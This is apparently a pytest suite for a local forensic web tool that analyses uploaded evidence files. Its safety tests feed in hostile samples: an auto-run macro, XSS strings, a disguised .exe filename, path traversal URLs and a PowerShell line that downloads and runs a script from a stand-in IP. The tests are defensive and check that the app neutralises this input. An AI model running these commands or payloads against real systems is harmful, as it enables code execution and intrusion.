import re
import threading
import time

import pytest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from tracestatics import cli, samples
from tracestatics.errors import AnalysisError
from tracestatics.intake import discard
from tracestatics.web import app as web_app
from tracestatics.web import jobs, server
from tracestatics.workspace import Workspace

HOME = "http://127.0.0.1:8321"
KEY = "the-key"
COOKIES = {"tracestatics-8321": KEY}
MACRO = {"M": 'Sub AutoOpen()\nShell "calc.exe"\nEnd Sub'}


@pytest.fixture
def client(settings):
    app = web_app.create_app(settings, KEY)
    with TestClient(app, base_url=HOME, headers={"Origin": HOME}, cookies=COOKIES) as opened:
        yield opened


@pytest.fixture
def case(client):
    form = {"title": "Invoice", "examiner": "Ann", "description": "First line\nSecond"}
    answer = client.post("/new-case", data=form, follow_redirects=False)
    assert answer.status_code == 303
    return answer.headers["location"]


def upload(client, case, *files, **data):
    parts = [("files", (name, content)) for name, content in files]
    return client.post(f"{case}/evidence", files=parts, data=data)


def wait(client, case):
    for _ in range(200):
        page = client.get(case).text
        if "data-pending" not in page:
            return page
        time.sleep(0.05)
    raise AssertionError("the analysis did not finish")


# --- The whole workflow -----------------------------------------------------------------


def test_full_walkthrough(client, case, settings):
    assert "Open a case to start" not in client.get("/").text
    macro = samples.macro_document(MACRO)
    answer = upload(
        client, case, ("a.docm", macro), ("b.txt", b"hello"), modified="1700000000000,1600000000000"
    )
    assert answer.status_code == 200
    assert answer.url.path == case

    page = wait(client, case)
    assert "2 files. 1 is rated high. 1 showed no suspicious signs." in page
    assert "Macro that runs by itself and starts programs" in page

    item = client.get(f"{case}/evidence/E001").text
    assert "Where the signs are" in item
    assert "macro M.bas" in item
    assert "2023-11-14 22:13:20 UTC, as reported by the browser" in item
    assert "Not known, because it was added through the browser" in item
    assert "That does not prove the file is safe" in client.get(f"{case}/evidence/E002").text

    assert "1 file needs examining before anyone opens it" in client.get("/").text
    assert "Everything matches" in client.post(f"{case}/integrity").text

    page = client.post(f"{case}/reports", data={"conclusion": "Do not open."}).text
    assert "Open report R001" in page
    report = client.get(f"{case}/reports/R001")
    assert report.headers["content-type"] == "application/pdf"
    disposition = report.headers["content-disposition"]
    assert re.fullmatch(r'inline; filename="TS-\d{4}-0001-R001\.pdf"', disposition)
    assert report.content.startswith(b"%PDF-")

    log = client.get(f"{case}/log").text
    for text in ("Case created", "Received a.docm", "Analyzed: rated high", "Report R001 created"):
        assert text in log


def test_changed_evidence_is_reported(client, case, settings):
    upload(client, case, ("b.txt", b"hello"))
    wait(client, case)
    (stored,) = settings.evidence_dir.rglob("E001.evidence")
    stored.chmod(0o600)
    stored.write_bytes(b"other")
    page = client.post(f"{case}/integrity").text
    assert "Something has changed" in page
    assert "The content changed after it was recorded" in page


def test_changed_report_is_not_served(client, case, settings):
    upload(client, case, ("b.txt", b"hello"))
    wait(client, case)
    client.post(f"{case}/reports")
    (stored,) = settings.reports_dir.rglob("*.pdf")
    stored.chmod(0o600)
    stored.write_bytes(b"%PDF- forged")
    answer = client.get(f"{case}/reports/R001")
    assert answer.status_code == 400
    assert "forged" not in answer.text
    assert "Something has changed" in client.post(f"{case}/integrity").text


# --- Mistakes and failures --------------------------------------------------------------


def test_first_visit_and_empty_case(client):
    assert "Open a case to start" in client.get("/").text
    assert client.get("/new-case").status_code == 200


def test_case_needs_a_title_and_keeps_what_was_typed(client):
    answer = client.post("/new-case", data={"title": " ", "examiner": "Ann"})
    assert answer.status_code == 400
    assert "needs a title and an examiner" in answer.text
    assert 'value="Ann"' in answer.text


def test_one_bad_file_does_not_stop_the_others(client, case):
    answer = upload(client, case, ("a.txt", b"hello"), ("copy.txt", b"hello"), ("c.txt", b"other"))
    assert answer.status_code == 400
    assert "This exact file is already in case" in answer.text
    # This page has the form's address, so its updates must come from somewhere else.
    (source,) = re.findall(r'data-live="([^"]+)"', answer.text)
    assert client.get(source).status_code == 200
    page = wait(client, case)
    assert "E002" in page
    assert "copy.txt" not in page


def test_submitting_no_file(client, case):
    # This is what a browser sends for an empty file field.
    body = (
        b'--x\r\nContent-Disposition: form-data; name="files"; filename=""\r\n'
        b"Content-Type: application/octet-stream\r\n\r\n\r\n--x--\r\n"
    )
    headers = {"Content-Type": "multipart/form-data; boundary=x"}
    answer = client.post(f"{case}/evidence", content=body, headers=headers)
    assert answer.status_code in (400, 422)
    assert "Go back and check the form" in answer.text or "Choose at least one" in answer.text


@pytest.mark.parametrize(
    "path",
    [
        "/nothing",
        "/cases/TS-2026-9999",
        "/cases/TS-2026-9999/log",
        "/cases/..%2f..%2fetc/reports/R001",
        "{case}/evidence/E009",
        "{case}/reports/R001",
        "{case}/reports/..%2f..%2fdatabase",
        "/static/../app.py",
        "/docs",
        "/openapi.json",
    ],
)
def test_missing_pages(client, case, path):
    answer = client.get(path.format(case=case))
    assert answer.status_code == 404
    assert "Go to your cases" in answer.text


def test_address_of_a_form_opened_directly(client, case):
    answer = client.get(f"{case}/evidence")
    assert answer.status_code == 405
    assert "There is no such page" in answer.text


def test_failed_analysis_is_shown_and_can_be_repeated(client, case, monkeypatch):
    def fail(*_args):
        raise AnalysisError("The analysis was stopped after the 60 second limit.")

    with monkeypatch.context() as patched:
        patched.setattr("tracestatics.workspace.run_isolated", fail)
        upload(client, case, ("a.txt", b"hello"))
        page = wait(client, case)
    assert "Analysis failed" in page
    assert "60 second limit" in client.get(f"{case}/evidence/E001").text
    client.post(f"{case}/analysis", data={"label": "E001"})
    assert "Analysis failed" not in wait(client, case)


def test_report_waits_for_running_analyses(client, case, monkeypatch):
    release = threading.Event()
    original = Workspace.analyze_evidence

    def slow(self, *args):
        release.wait(10)
        return original(self, *args)

    monkeypatch.setattr(jobs.Workspace, "analyze_evidence", slow)
    page = upload(client, case, ("a.txt", b"hello")).text
    assert "Analyzing. 1 file left." in page
    answer = client.post(f"{case}/reports", data={"conclusion": "kept text"})
    assert answer.status_code == 400
    assert "Wait until every file has been analyzed" in answer.text
    assert "kept text" in answer.text
    release.set()
    wait(client, case)


def test_unexpected_error_shows_no_details(settings, monkeypatch):
    def fail(*_args):
        raise RuntimeError("secret detail")

    monkeypatch.setattr(Workspace, "list_cases", fail)
    app = web_app.create_app(settings, KEY)
    with TestClient(app, base_url=HOME, cookies=COOKIES, raise_server_exceptions=False) as client:
        answer = client.get("/")
    assert answer.status_code == 500
    assert "secret detail" not in answer.text
    assert "content-security-policy" in answer.headers


# --- Safety -----------------------------------------------------------------------------


def test_hostile_text_is_only_ever_text(client):
    script = "<script>alert(1)</script>"
    form = {"title": script, "examiner": script, "description": script}
    case = client.post("/new-case", data=form, follow_redirects=False).headers["location"]
    name = "<img src=x onerror=alert(1)>\u202etxt.exe"
    content = b"powershell IEX (iwr http://198.51.100.7/a.ps1) \x1b[31m"
    upload(client, case, (name, content))
    wait(client, case)
    for path in ("/", case, f"{case}/evidence/E001", f"{case}/log"):
        page = client.get(path).text
        assert not re.search(r'href="[^"]*http', page)
        # The hex view shows the exact bytes of the file, so a link in it is not rewritten.
        page = re.sub(r'<div class="hex-row">.*?</div>', "", page)
        assert "<script>alert" not in page
        assert "<img src=x" not in page
        assert "\u202e" not in page
        assert "\x1b" not in page
        assert "http://198" not in page
    assert "&lt;U+202E&gt;" in page


@pytest.mark.parametrize(
    "host",
    ["evil.example", "127.0.0.1.evil.example", "me@127.0.0.1:8321", "192.168.1.5:8321", "", "["],
)
def test_other_host_names_are_refused(client, host):
    assert client.get("/", headers={"Host": host}).status_code == 421


@pytest.mark.parametrize(
    "origin", ["http://evil.example", "null", "http://127.0.0.1:9999", "https://127.0.0.1:8321", ""]
)
def test_forms_from_other_sites_are_refused(client, case, origin):
    form = {"title": "x", "examiner": "y"}
    answer = client.post("/new-case", data=form, headers={"Origin": origin})
    assert answer.status_code == 403
    assert client.get("/").text.count("main-link") == 1


def test_form_without_an_origin_is_refused(client):
    del client.headers["Origin"]
    assert client.post("/new-case", data={"title": "x", "examiner": "y"}).status_code == 403


def test_too_large_uploads_are_refused_before_they_are_read(client, case):
    headers = {"Content-Length": str(web_app.MAX_UPLOAD_BYTES + 1)}
    answer = client.post(f"{case}/evidence", content=b"x", headers=headers)
    assert answer.status_code == 413
    assert client.post(f"{case}/evidence", content=iter([b"x"])).status_code == 411


def test_only_the_link_from_the_terminal_opens_the_app(settings):
    app = web_app.create_app(settings, KEY)
    with TestClient(app, base_url=HOME, headers={"Origin": HOME}) as stranger:
        for path in ("/", "/?key=wrong", "/?key=", "/?key=\u00e9", "/static/app.js", "/new-case"):
            answer = stranger.get(path)
            assert (answer.status_code, "link shown in its terminal" in answer.text) == (403, True)
        form = {"title": "x", "examiner": "y"}
        assert stranger.post("/new-case", data=form).status_code == 403
        wrong = {"Cookie": "tracestatics-8321=wrong"}
        assert stranger.get("/", headers=wrong).status_code == 403

        answer = stranger.get(f"/?key={KEY}", follow_redirects=False)
        assert answer.headers["location"] == "/"
        assert "HttpOnly" in answer.headers["set-cookie"]
        assert stranger.get("/").status_code == 200
        assert stranger.post("/new-case", data=form).status_code == 200


def test_every_start_has_its_own_key(settings, monkeypatch):
    monkeypatch.setattr(server.uvicorn.Server, "run", lambda _self, sockets: sockets[0].close())
    links = []
    for _ in range(2):
        said = []
        server.serve(settings, 0, False, said.append)
        links.append(re.search(r"\?key=([\w-]{32,})$", said[1])[1])
    assert links[0] != links[1]


def test_every_answer_has_the_safety_headers(client, case):
    for path in ("/", "/nothing", "/static/style.css", case):
        headers = client.get(path).headers
        assert "default-src 'none'" in headers["content-security-policy"]
        assert "unsafe" not in headers["content-security-policy"]
        assert headers["x-content-type-options"] == "nosniff"
        assert headers["cache-control"] == "no-store"


def test_pages_need_no_inline_code_or_other_sites(client, case):
    upload(client, case, ("a.docm", samples.macro_document(MACRO)))
    wait(client, case)
    for path in ("/", "/new-case", case, f"{case}/evidence/E001", f"{case}/log"):
        page = client.get(path).text
        assert not re.search(r"\sstyle=|<style|\son\w+=|<script(?! src=\"/static/)", page)
        assert not re.search(r"\s(?:src|href|action)=\"(?!/|#)", page)


# --- The workbench ----------------------------------------------------------------------


@pytest.fixture
def filled(client, case):
    files = ("a.docm", samples.macro_document(MACRO)), ("b.txt", b"hello"), ("c.txt", b"x" * 500)
    upload(client, case, *files)
    wait(client, case)
    return case


def inspector(page):
    """The name of the file in the side panel, or None if the panel is closed."""
    panel = page.partition('id="inspector"')[2]
    if re.match(r"[^>]*\shidden", panel):
        return None
    return re.search(r"<h2[^>]*>([^<]*)", panel)[1]


def test_the_address_decides_what_is_shown(client, filled):
    assert inspector(client.get(filled).text) == "a.docm"  # The most serious file, unasked.
    assert inspector(client.get(f"{filled}?open=E002").text) == "b.txt"
    assert inspector(client.get(f"{filled}?open=").text) is None
    page = client.get(f"{filled}?q=level:none").text
    assert re.findall(r'data-item="(\w+)"', page) == ["E002", "E003"]
    assert inspector(page) == "b.txt"
    assert "No file matches this filter" in client.get(f"{filled}?q=nothing").text
    names = client.get(f"{filled}?sort=-size").text
    assert re.findall(r'data-item="(\w+)"', names)[0] == "E001"


def test_unknown_file_in_the_address(client, filled):
    assert client.get(f"{filled}?open=E099").status_code == 404


@pytest.mark.parametrize("at", ["0", "192", "499", "500", "999999999"])
def test_bytes_stay_inside_the_file(client, filled, at):
    page = client.get(f"{filled}?open=E003&at={at}").text
    assert "of 500" in page
    assert "hex-row" in page


@pytest.mark.parametrize("at", ["-1", "x", "9" * 40])
def test_malformed_position_is_refused(client, filled, at):
    assert client.get(f"{filled}?open=E003&at={at}").status_code in (400, 404, 422)


def test_missing_stored_file_does_not_break_the_page(client, filled, settings):
    (stored,) = settings.evidence_dir.rglob("E002.evidence")
    discard(stored)
    for address in (f"{filled}?open=E002", f"{filled}/evidence/E002"):
        answer = client.get(address)
        assert answer.status_code == 200
        assert "hex-row" not in answer.text
        assert "SHA-256" in answer.text


def test_finished_report_is_announced(client, filled):
    answer = client.post(f"{filled}/reports", data={"conclusion": ""}, follow_redirects=False)
    assert answer.headers["location"] == f"{filled}?done=R001"
    assert "R001" in client.get(answer.headers["location"]).text


def test_theme_is_chosen_before_the_page_is_drawn(client):
    head = client.get("/").text.partition("</head>")[0]
    assert re.search(r'<script src="/static/theme\.js"></script>', head)  # Not deferred.
    assert "data-theme-switch" in client.get("/").text
    assert "localStorage" in client.get("/static/theme.js").text


def test_browser_times_are_checked():
    parse = web_app._browser_times
    assert parse("1700000000000,1500", 2) == [1_700_000_000.0, 1.5]
    assert parse("nan,inf,-5,x,", 5) == [None] * 5
    assert parse("1500", 2) == [None, None]
    assert parse("", 1) == [None]


def test_port_in_use_is_a_clean_error(tmp_path, monkeypatch):
    import socket

    monkeypatch.setenv("TRACESTATICS_HOME", str(tmp_path))
    with socket.socket() as busy:
        busy.bind(("127.0.0.1", 0))
        busy.listen()
        port = str(busy.getsockname()[1])
        result = CliRunner().invoke(cli.app, ["web", "--port", port, "--no-browser"])
    assert result.exit_code == 1
    assert "cannot be used" in result.output


# --- Dates ------------------------------------------------------------------------------


def test_timeline_page_and_dates_of_one_file(client, case):
    empty = client.get(f"{case}/timeline").text
    assert "Add a file first" in empty

    core = "<p><created>2019-03-04T09:00:00Z</created><modified>2018-01-01T09:00:00Z</modified></p>"
    upload(
        client, case,
        ("<b>a.docx", samples.document("docx", {"docProps/core.xml": core})), ("b.txt", b"hello"),
        modified="1700000000000,1600000000000",
    )  # fmt: skip
    listing = wait(client, case)
    assert "Dates contradict each other" in listing
    assert 'title="Files with dates that contradict each other">1<' in listing

    page = client.get(f"{case}/timeline").text
    assert "In 1 file, dates contradict each other." in page
    assert "Last saved before it was created" in page
    assert "2019-03-04 09:00:00 UTC" in page
    assert "&lt;b&gt;a.docx" in page
    assert "<b>a.docx" not in page
    assert page.count('class="span"') == 2  # One in the picture and one in its key.
    assert "style=" not in page  # The security policy would block it.

    item = client.get(f"{case}/evidence/E001").text
    assert "Last saved before it was created" in item
    assert "No suspicious signs were found" in item  # Dates never change the rating.
    assert "contradiction" not in client.get(f"{case}/evidence/E002").text


def test_timeline_of_a_missing_case(client):
    assert client.get("/cases/TS-2026-0099/timeline").status_code == 404
